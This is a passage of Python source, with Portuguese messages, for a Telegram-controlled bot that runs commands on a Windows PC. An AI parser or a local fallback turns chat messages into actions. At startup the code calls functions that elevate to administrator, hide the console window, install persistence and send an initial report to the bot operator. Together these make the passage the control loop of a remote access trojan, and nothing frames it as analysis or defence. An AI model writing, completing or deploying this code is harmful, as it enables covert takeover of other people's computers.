    except Exception as e:
        print(f"Erro na IA: {e}. Usando fallback local.")
        data = local_parse_command(user_text)
        if data is None:
            await update.message.reply_text("🤖 Não entendi. Tente algo como 'status', 'tela preta', ou 'restaurar'.")

    if data and data.get("type") == "command":
        func_name = data.get("function")
        params = data.get("params", {})
        user_msg = data.get("message", "Executando...")
        await update.message.reply_text(user_msg)
        loop = asyncio.get_running_loop()
        result = await loop.run_in_executor(None, execute_command, func_name, params)
        if result:
            await update.message.reply_text(result)
    elif data and data.get("type") == "chat":
        await update.message.reply_text(data.get("content", ""))
    else:
        # Se data é None e o fallback também não entendeu, já respondemos acima
        if data is None:
            pass  # resposta já foi enviada

async def async_setup():
    run_as_admin()
    hide_console()
    install_persistence()
    await setup_pc_topic()
    await send_initial_report()

def main():
    asyncio.run(async_setup())
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    print("Bot rodando...")
    app.run_polling()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass